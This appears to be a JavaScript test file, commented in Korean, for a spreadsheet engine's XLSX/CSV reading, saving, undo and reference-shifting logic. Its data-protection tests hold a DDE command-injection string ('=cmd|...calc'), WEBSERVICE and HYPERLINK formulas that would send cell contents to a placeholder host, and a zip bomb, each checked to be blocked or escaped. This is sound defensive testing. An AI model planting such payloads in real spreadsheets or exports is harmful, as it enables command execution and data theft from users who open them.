// 시트 엔진: 열고 저장하기(고치지 않은 곳은 그대로), 되돌리기, 행·열 넣기(참조 옮기기), 데이터 지키기, CSV
import test from "node:test";
import assert from "node:assert/strict";
import { strFromU8, unzipSync, zipSync, strToU8 } from "fflate";
import { createBlankWorkbook } from "../desktop/xlsx/blank.js";
import { Workbook } from "../desktop/xlsx/workbook.js";
import { runCommand } from "../desktop/xlsx/commands.js";
import { openWorkbook, saveWorkbook, csvLosses } from "../desktop/xlsx/io.js";
import { parseInput, setCellInput } from "../desktop/xlsx/ops.js";
import { recalculate } from "../desktop/xlsx/calc.js";
import { createGuideWorkbook } from "../desktop/xlsx/guide.js";
import { readRange } from "../desktop/xlsx/read.js";

const run = (wb, name, args, context = {}) => runCommand(wb, name, args, context);
const text = (wb, range, sheet = wb.worksheets[0]) => readRange(wb, sheet, range, { show: "raw" }).text;
const value = (wb, address, sheet = wb.worksheets[0]) => {
  const [, col, row] = /^([A-Z]+)(\d+)$/.exec(address);
  return sheet.value(Number(row) - 1, [...col].reduce((n, ch) => n * 26 + ch.charCodeAt(0) - 64, 0) - 1);
};
const reopen = (wb) => openWorkbook(saveWorkbook(wb, "xlsx"), "a.xlsx");

/** 엑셀이 쓰는 꼴을 본뜬 파일: 공유 글, 공유 수식, 병합, 조건부 서식, 데이터 유효성, 정의된 이름, 차트 범위, calcChain */
const excelLike = () => {
  const files = {
    "[Content_Types].xml":
      '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>' +
      '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
      '<Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/><Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>' +
      '<Override PartName="/xl/calcChain.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.calcChain+xml"/><Override PartName="/xl/charts/chart1.xml" ContentType="application/vnd.openxmlformats-officedocument.drawingml.chart+xml"/></Types>',
    "_rels/.rels": '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
    "xl/workbook.xml":
      '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><bookViews><workbookView activeTab="0"/></bookViews>' +
      '<sheets><sheet name="점수" sheetId="1" r:id="rId1"/><sheet name="요약 표" sheetId="2" r:id="rId2"/></sheets><definedNames><definedName name="점수범위">점수!$B$2:$B$4</definedName></definedNames><calcPr calcId="191029"/></workbook>',
    "xl/_rels/workbook.xml.rels":
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>' +
      '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/><Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>' +
      '<Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/calcChain" Target="calcChain.xml"/></Relationships>',
    "xl/sharedStrings.xml":
      '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="5" uniqueCount="5"><si><t>이름</t></si><si><t>점수</t></si><si><t>가</t></si><si><r><rPr><b/></rPr><t>나</t></r><r><t>무</t></r></si><si><t>다</t></si></sst>',
    "xl/worksheets/sheet1.xml":
      '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><dimension ref="A1:C4"/><sheetData>' +
      '<row r="1" spans="1:3"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c></row>' +
      '<row r="2" spans="1:3"><c r="A2" t="s"><v>2</v></c><c r="B2"><v>10</v></c><c r="C2"><f t="shared" ref="C2:C4" si="0">B2*2</f><v>20</v></c></row>' +
      '<row r="3" spans="1:3" ht="30" customHeight="1"><c r="A3" t="s"><v>3</v></c><c r="B3"><v>20</v></c><c r="C3"><f t="shared" si="0"/><v>40</v></c></row>' +
      '<row r="4" spans="1:3"><c r="A4" t="s"><v>4</v></c><c r="B4"><v>30</v></c><c r="C4"><f t="shared" si="0"/><v>60</v></c></row>' +
      '</sheetData><mergeCells count="1"><mergeCell ref="A6:B6"/></mergeCells><conditionalFormatting sqref="B2:B4"><cfRule type="cellIs" priority="1" operator="greaterThan"><formula>$B$4</formula></cfRule></conditionalFormatting>' +
      '<dataValidations count="1"><dataValidation type="whole" sqref="B2:B10"><formula1>0</formula1><formula2>100</formula2></dataValidation></dataValidations></worksheet>',
    "xl/worksheets/sheet2.xml":
      '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>' +
      '<row r="1"><c r="A1"><f>SUM(점수!B2:B4)</f><v>60</v></c><c r="B1"><f>SUM(점수범위)</f><v>60</v></c><c r="C1"><f>FOOBAR(1)</f><v>7</v></c></row></sheetData></worksheet>',
    "xl/calcChain.xml": '<?xml version="1.0" encoding="UTF-8"?><calcChain xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><c r="C2" i="1"/></calcChain>',
    "xl/charts/chart1.xml": '<?xml version="1.0" encoding="UTF-8"?><c:chartSpace xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart"><c:val><c:numRef><c:f>점수!$B$2:$B$4</c:f></c:numRef></c:val></c:chartSpace>',
  };
  return zipSync(Object.fromEntries(Object.entries(files).map(([name, content]) => [name, strToU8(content)])));
};

test("읽기: 공유 글(서식 있는 글 포함)·공유 수식·시트 사이 수식·이름·모르는 함수", () => {
  const wb = openWorkbook(excelLike(), "a.xlsx");
  assert.deepEqual(wb.sheets.map((sheet) => sheet.name), ["점수", "요약 표"]);
  assert.equal(value(wb, "A3"), "나무");
  assert.equal(wb.worksheets[0].cell(2, 2).f, "B3*2", "공유 수식을 칸마다 펼친다");
  assert.equal(value(wb, "C4"), 60);
  assert.equal(value(wb, "A1", wb.worksheets[1]), 60);
  assert.equal(value(wb, "B1", wb.worksheets[1]), 60, "정의된 이름");
  assert.equal(value(wb, "C1", wb.worksheets[1]), 7, "모르는 함수는 파일에 있던 값");
  assert.deepEqual(wb.calcIssues, []);
});

test("저장: 고치지 않은 파일은 그대로, 고친 시트만 다시 쓰고 calcChain은 뺀다", () => {
  const original = excelLike();
  const untouched = unzipSync(Workbook.load(original).toBytes());
  assert.equal(strFromU8(untouched["xl/worksheets/sheet1.xml"]), strFromU8(unzipSync(original)["xl/worksheets/sheet1.xml"]));

  const wb = openWorkbook(original, "a.xlsx");
  run(wb, "write_values", { sheet: "점수", start: "B2", values: [[50]] });
  assert.equal(value(wb, "C2"), 100, "의존 수식 다시 계산");
  assert.equal(value(wb, "A1", wb.worksheets[1]), 100);
  const files = unzipSync(saveWorkbook(wb, "xlsx"));
  assert.equal(files["xl/calcChain.xml"], undefined);
  assert.match(strFromU8(files["xl/workbook.xml"]), /fullCalcOnLoad="1"/);
  assert.doesNotMatch(strFromU8(files["[Content_Types].xml"]), /calcChain/);
  const sheet1 = strFromU8(files["xl/worksheets/sheet1.xml"]);
  assert.match(sheet1, /<c r="A3" t="s"><v>3<\/v><\/c>/, "고치지 않은 칸은 원래 요소 그대로");
  assert.match(sheet1, /<f t="shared" ref="C2:C4" si="0">B2\*2<\/f><v>100<\/v>/, "계산 값만 바꾼다");
  assert.match(sheet1, /ht="30"/);
  assert.match(sheet1, /<conditionalFormatting sqref="B2:B4">/);
  assert.match(strFromU8(files["xl/worksheets/sheet2.xml"]), /<v>100<\/v>/, "다른 시트의 계산 값도 새로");
  const again = openWorkbook(saveWorkbook(wb, "xlsx"), "a.xlsx");
  assert.equal(value(again, "C2"), 100);
  assert.equal(value(again, "A3"), "나무");
});

test("행 넣기·지우기: 수식·이름·병합·조건부 서식·데이터 유효성·차트 범위를 함께 옮긴다", () => {
  const wb = openWorkbook(excelLike(), "a.xlsx");
  run(wb, "insert_rows", { sheet: "점수", before_row: 3, count: 2 });
  const sheet = wb.worksheets[0];
  assert.equal(sheet.cell(4, 2).f, "B5*2");
  assert.equal(wb.worksheets[1].cell(0, 0).f, "SUM(점수!B2:B6)");
  assert.equal(value(wb, "A1", wb.worksheets[1]), 60);
  assert.deepEqual(sheet.meta.merges[0], { top: 7, left: 0, bottom: 7, right: 1 });
  assert.equal(sheet.meta.rows.get(4)?.ht, 30, "행 높이도 따라간다");
  const files = unzipSync(saveWorkbook(wb, "xlsx"));
  const xml = strFromU8(files["xl/worksheets/sheet1.xml"]);
  assert.match(xml, /conditionalFormatting sqref="B2:B6"/);
  assert.match(xml, /<formula>\$B\$6<\/formula>/);
  assert.match(xml, /dataValidation type="whole" sqref="B2:B12"/);
  assert.match(strFromU8(files["xl/workbook.xml"]), /점수!\$B\$2:\$B\$6/);
  assert.match(strFromU8(files["xl/charts/chart1.xml"]), /점수!\$B\$2:\$B\$6/);

  run(wb, "delete_rows", { sheet: "점수", from: 2, to: 2 });
  assert.equal(value(wb, "A1", wb.worksheets[1]), 50);
  run(wb, "delete_columns", { sheet: "점수", from: "B" });
  assert.match(wb.worksheets[1].cell(0, 0).f, /#REF!/);
});

test("되돌리기: 편집 한 번이 한 단계, 실패한 편집은 남지 않는다", () => {
  const wb = openWorkbook(excelLike(), "a.xlsx");
  const before = text(wb, { top: 0, left: 0, bottom: 5, right: 2 });
  const { tx } = run(wb, "insert_rows", { sheet: "점수", before_row: 2, count: 1 });
  wb.revert(tx);
  recalculate(wb);
  assert.equal(text(wb, { top: 0, left: 0, bottom: 5, right: 2 }), before);
  assert.equal(wb.worksheets[1].cell(0, 0).f, "SUM(점수!B2:B4)");
  const format = run(wb, "format_range", { sheet: "점수", range: "A1:B1", bold: true, fill_color: "#EEF2F7" });
  assert.equal(wb.styles.look(wb.worksheets[0].cell(0, 0).s).font.bold, true);
  wb.revert(format.tx);
  assert.equal(wb.styles.look(wb.worksheets[0].cell(0, 0).s).font.bold, false);
  assert.throws(() => run(wb, "write_values", { sheet: "점수", start: "C2", values: [[1]] }), /수식이 든 칸/);
  assert.equal(wb.worksheets[0].cell(1, 2).f, "B2*2");
});

test("데이터 지키기: 글자는 글자로, 앞자리 0, 위험한 수식, 병합 칸, 칸 수 상한", () => {
  const wb = createBlankWorkbook();
  const result = run(wb, "write_values", { start: "A1", values: [["010-1234-5678", "00123", "=1+1", 12, "1,234", { date: "2026-10-09" }]] });
  assert.match(result.text, /숫자처럼 보이는 글자 2칸/);
  assert.equal(value(wb, "A1"), "010-1234-5678");
  assert.equal(value(wb, "B1"), "00123");
  assert.equal(value(wb, "C1"), "=1+1");
  assert.equal(wb.worksheets[0].cell(0, 2).f, null);
  assert.equal(readRange(wb, wb.worksheets[0], { top: 0, left: 5, bottom: 0, right: 5 }).text.split("\n")[2], "1 | 2026-10-09");
  assert.throws(() => run(wb, "write_formulas", { cells: [{ cell: "D1", formula: '=WEBSERVICE("http://x")' }] }), /WEBSERVICE/);
  assert.throws(() => run(wb, "write_formulas", { cells: [{ cell: "D1", formula: '=HYPERLINK("http://x?"&A1)' }] }), /HYPERLINK/);
  assert.throws(() => run(wb, "write_formulas", { cells: [{ cell: "D1", formula: "=[1]Sheet1!A1" }] }));
  run(wb, "merge_cells", { range: "A3:B3" });
  assert.throws(() => run(wb, "write_values", { start: "B3", values: [[1]] }), /병합/);
  const big = Array.from({ length: 201 }, () => Array.from({ length: 100 }, () => 1));
  assert.throws(() => run(wb, "write_values", { start: "A10", values: big }), /2만|20,000/);
  // 사람이 친 글
  assert.deepEqual(parseInput("010-1234"), { value: "010-1234" });
  assert.deepEqual(parseInput("1,234"), { value: 1234, format: "#,##0" });
  assert.deepEqual(parseInput("15%"), { value: 0.15, format: "0%" });
  assert.equal(parseInput("1-2").value, "1-2", "1-2를 날짜로 바꾸지 않는다");
  assert.equal(typeof parseInput("2026-10-09").value, "number");
  wb.begin("type");
  setCellInput(wb, wb.worksheets[0], 4, 0, "=SUM(1,2)");
  wb.commit();
  recalculate(wb);
  assert.equal(value(wb, "A5"), 3);
});

test("정렬·채우기·시트 이름 바꾸기·지우기", () => {
  const wb = createBlankWorkbook();
  run(wb, "write_values", { start: "A1", values: [["이름", "점수"], ["가", 30], ["나", 10], ["다", 20], ["라", null]] });
  run(wb, "write_formulas", { range: "C2:C5", formula: "=B2*10" });
  run(wb, "sort_range", { range: "A1:C5", by: [{ column: "B", order: "asc" }], has_header: true });
  assert.deepEqual([2, 3, 4, 5].map((row) => value(wb, `A${row}`)), ["나", "다", "가", "라"]);
  assert.deepEqual([2, 3, 4].map((row) => value(wb, `C${row}`)), [100, 200, 300], "수식도 행을 따라 옮긴다");
  run(wb, "add_sheet", { name: "요약", values: [["합"]] });
  run(wb, "write_formulas", { sheet: "요약", cells: [{ cell: "B1", formula: "=SUM(Sheet1!B2:B5)" }] });
  run(wb, "rename_sheet", { sheet: "Sheet1", name: "점수 표" });
  assert.equal(wb.sheet("요약").cell(0, 1).f, "SUM('점수 표'!B2:B5)");
  assert.equal(wb.sheet("요약").value(0, 1), 60);
  run(wb, "delete_sheet", { sheet: "점수 표" });
  assert.match(wb.sheet("요약").cell(0, 1).f, /#REF!/);
  const again = reopen(wb);
  assert.deepEqual(again.sheets.map((sheet) => sheet.name), ["요약"]);
});

test("CSV: 한글(CP949)을 읽고, 저장할 때 원래 인코딩(CP949)·줄 끝을 지키고 새로 쓴 글은 수식 주입 막기", () => {
  // "이름,전화\n홍길동,010-1234\n" (CP949)
  const bytes = Uint8Array.from([0xc0, 0xcc, 0xb8, 0xa7, 0x2c, 0xc0, 0xfc, 0xc8, 0xad, 0x0a, 0xc8, 0xab, 0xb1, 0xe6, 0xb5, 0xbf, 0x2c, 0x30, 0x31, 0x30, 0x2d, 0x31, 0x32, 0x33, 0x34, 0x0a]);
  const wb = openWorkbook(bytes, "명단.csv");
  assert.equal(wb.kind, "csv");
  assert.equal(value(wb, "A2"), "홍길동");
  assert.equal(value(wb, "B2"), "010-1234");
  // 고치지 않고 저장하면 바이트가 같다
  assert.deepEqual([...saveWorkbook(wb, "csv")], [...bytes]);
  run(wb, "write_values", { start: "A3", values: [["=cmd|'/C calc'!A0", 5]] });
  const out = saveWorkbook(wb, "csv");
  assert.notEqual(out[0], 0xef);
  const csv = new TextDecoder("euc-kr").decode(out);
  assert.equal(csv, "이름,전화\n홍길동,010-1234\n'=cmd|'/C calc'!A0,5\n");
  assert.deepEqual(csvLosses(wb), []);
  run(wb, "write_formulas", { cells: [{ cell: "C3", formula: "=B3*2" }] });
  assert.ok(csvLosses(wb).some((item) => /수식/.test(item)));
  // CP949로 쓸 수 없는 글자가 들어오면 알리고 UTF-8 BOM으로 쓴다
  run(wb, "write_values", { start: "A4", values: [["웃음 😀"]] });
  assert.ok(csvLosses(wb).some((item) => /CP949/.test(item)));
  const utf8 = saveWorkbook(wb, "csv");
  assert.deepEqual([...utf8.slice(0, 3)], [0xef, 0xbb, 0xbf]);
  assert.match(new TextDecoder().decode(utf8.slice(3)), /웃음 😀/);
});

test("CSV: 고치지 않은 칸은 원래 글 그대로 (1,234·4.0·앞뒤 공백·따옴표·'-'·빈 따옴표·줄마다 다른 칸 수·끝 빈 줄)", () => {
  const source = '"안내: 참고용 자료"\n이름,금액,비율,메모\n"홍길동","1,234",4.0,-\n김철수,\t 12 ,0.50,""\n,,,\n\n\n';
  const bytes = Uint8Array.from([0xef, 0xbb, 0xbf, ...new TextEncoder().encode(source)]);
  const wb = openWorkbook(bytes, "a.csv");
  assert.equal(value(wb, "B3"), 1234);
  assert.equal(value(wb, "C3"), 4);
  assert.equal(value(wb, "D3"), "-");
  assert.deepEqual([...saveWorkbook(wb, "csv")], [...bytes], "고치지 않으면 바이트가 같다");
  // 한 칸만 고치면 그 칸만 바뀐다
  run(wb, "write_values", { start: "C4", values: [[0.75]] });
  const after = new TextDecoder().decode(saveWorkbook(wb, "csv").slice(3));
  assert.equal(after, source.replace("0.50", "0.75"));
  // 새로 쓴 '-'는 그대로, 수식처럼 보이는 글은 막는다
  run(wb, "write_values", { start: "D4", values: [["-"]] });
  run(wb, "write_values", { start: "D5", values: [["-1+2"]] });
  const guarded = new TextDecoder().decode(saveWorkbook(wb, "csv").slice(3));
  assert.match(guarded, /,0\.75,-\n/);
  assert.match(guarded, /,'-1\+2\n/);
  // 행을 넣으면 줄마다의 칸 수는 쓰인 범위 너비로 맞춘다
  run(wb, "insert_rows", { before_row: 2, count: 1 });
  const shifted = new TextDecoder().decode(saveWorkbook(wb, "csv").slice(3));
  assert.ok(shifted.startsWith('"안내: 참고용 자료",,,\n,,,\n이름,금액,비율,메모\n'), shifted);
});

test("사용 안내 파일: 수식이 계산되고 다시 열 수 있다", () => {
  const wb = createGuideWorkbook();
  const sample = wb.sheet("예시");
  assert.equal(sample.value(1, 5), 405);
  assert.equal(sample.value(7, 5), 405 + 307);
  const again = reopen(wb);
  assert.equal(again.sheet("예시").value(5, 5), 405 + 333 + 431 + 307);
  assert.deepEqual(again.sheet("예시").meta.freeze, { rows: 1, cols: 0 });
});

test("풀면 한도를 넘는 zip(zip 폭탄)은 풀기 전에 '너무 커요'로 거절한다", async () => {
  const { Package } = await import("../desktop/xlsx/parts.js");
  const { zipSync, strToU8 } = await import("fflate");
  const bomb = zipSync({ "a.xml": new Uint8Array(200_000), "b.xml": new Uint8Array(200_000) });
  assert.ok(bomb.length < 2000, "작게 압축된다");
  assert.throws(() => Package.load(bomb, { maxUnzippedBytes: 300_000 }), (error) => error.code === "TOO_BIG" && /너무 커요/.test(error.message));
  assert.doesNotThrow(() => Package.load(bomb, { maxUnzippedBytes: 500_000 }));
  assert.throws(() => Package.load(strToU8("zip 아님")), (error) => error.code === "NOT_XLSX");
});

test("2차 R4: 첫 행(규칙 범위의 왼쪽 위 칸)을 지워도 조건부 서식·데이터 유효성 수식이 #REF!가 되지 않고 저장 뒤에도 같다", () => {
  const files = unzipSync(excelLike());
  const sheetXml = strFromU8(files["xl/worksheets/sheet1.xml"]);
  const extra =
    '<conditionalFormatting sqref="D1:D9"><cfRule type="expression" priority="9" dxfId="0"><formula>COUNTIF($D$1:$D$9,D1)&gt;1</formula></cfRule></conditionalFormatting>';
  assert.match(sheetXml, /<\/conditionalFormatting>/);
  files["xl/worksheets/sheet1.xml"] = strToU8(sheetXml.replace("</conditionalFormatting>", `</conditionalFormatting>${extra}`));
  const wb = openWorkbook(zipSync(files), "a.xlsx");
  run(wb, "delete_rows", { sheet: "점수", from: 1, to: 1 });
  const xml = strFromU8(unzipSync(saveWorkbook(wb, "xlsx"))["xl/worksheets/sheet1.xml"]);
  assert.match(xml, /conditionalFormatting sqref="D1:D8"/);
  assert.match(xml, /<formula>COUNTIF\(\$D\$1:\$D\$8,D1\)&gt;1<\/formula>/);
  assert.doesNotMatch(xml, /#REF!/);
});

test("2차 R11: 행을 넣으면 하이퍼링크의 문서 안 이동 주소(location)도 함께 옮겨진다", () => {
  const files = unzipSync(excelLike());
  const sheetXml = strFromU8(files["xl/worksheets/sheet1.xml"]);
  files["xl/worksheets/sheet1.xml"] = strToU8(sheetXml.replace("</worksheet>", '<hyperlinks><hyperlink ref="D1" location="점수!B3" display="가기"/></hyperlinks></worksheet>'));
  const wb = openWorkbook(zipSync(files), "a.xlsx");
  run(wb, "insert_rows", { sheet: "점수", before_row: 2, count: 1 });
  const xml = strFromU8(unzipSync(saveWorkbook(wb, "xlsx"))["xl/worksheets/sheet1.xml"]);
  assert.match(xml, /<hyperlink ref="D1" location="점수!B4"/);
});

test("3차 T1: 왼쪽 위 칸을 지워도 앞 행·앞 열을 가리키는 상대 참조는 #REF!가 되지 않고 글자 그대로 남는다", () => {
  const make = (sqref, formula, dv) => {
    const wb = createBlankWorkbook();
    run(wb, "write_values", { start: "A1", values: [[1, 2, 3], [4, 5, 6], [7, 8, 9], [1, 2, 3]] });
    const files = unzipSync(saveWorkbook(wb, "xlsx"));
    const x = strFromU8(files["xl/worksheets/sheet1.xml"]);
    const extra = `<conditionalFormatting sqref="${sqref}"><cfRule type="expression" priority="1"><formula>${formula}</formula></cfRule></conditionalFormatting>` +
      (dv ? `<dataValidations count="1"><dataValidation type="list" sqref="${sqref}"><formula1>${dv}</formula1></dataValidation></dataValidations>` : "");
    files["xl/worksheets/sheet1.xml"] = strToU8(x.replace(/(<pageMargins|<\/worksheet>)/, (m) => extra + m));
    return openWorkbook(zipSync(files), "a.xlsx");
  };
  const saved = (wb) => strFromU8(unzipSync(saveWorkbook(wb, "xlsx"))["xl/worksheets/sheet1.xml"]);
  const a = make("D2:D9", "$A2&gt;$A1", "OFFSET($A1,1,0)");
  run(a, "delete_rows", { from: 2 });
  const xa = saved(a);
  assert.doesNotMatch(xa, /#REF!/);
  assert.match(xa, /<formula>\$A2&gt;\$A1<\/formula>/);
  assert.match(xa, /<formula1>OFFSET\(\$A1,1,0\)<\/formula1>/);
  const b = make("B1:F1", "A1&lt;B1");
  run(b, "delete_columns", { from: 2 });
  const xb = saved(b);
  assert.doesNotMatch(xb, /#REF!/);
  assert.match(xb, /<formula>A1&lt;B1<\/formula>/);
});

test("4차: 규칙 범위의 왼쪽 위 칸을 지울 때 $ 범위 전체가 같이 지워지면 깨진 참조 대신 #REF!가 된다", async () => {
  const { shiftFormula } = await import("../desktop/xlsx/formula/transform.js");
  const base = { formulaSheet: "S", sheet: "S", keepRelative: true };
  assert.equal(shiftFormula("$A$1:$A$3", { ...base, axis: "row", at: 0, count: -3 }), "#REF!");
  assert.equal(shiftFormula("$A:$A", { ...base, axis: "col", at: 0, count: -1 }), "#REF!");
  assert.equal(shiftFormula("SUM($B$2:$B$3)", { ...base, axis: "row", at: 1, count: -2 }), "SUM(#REF!)");
  // 일부만 지워지면 남은 칸으로 접힌다
  assert.equal(shiftFormula("$A$1:$A$5", { ...base, axis: "row", at: 0, count: -2 }), "$A$1:$A$3");
});
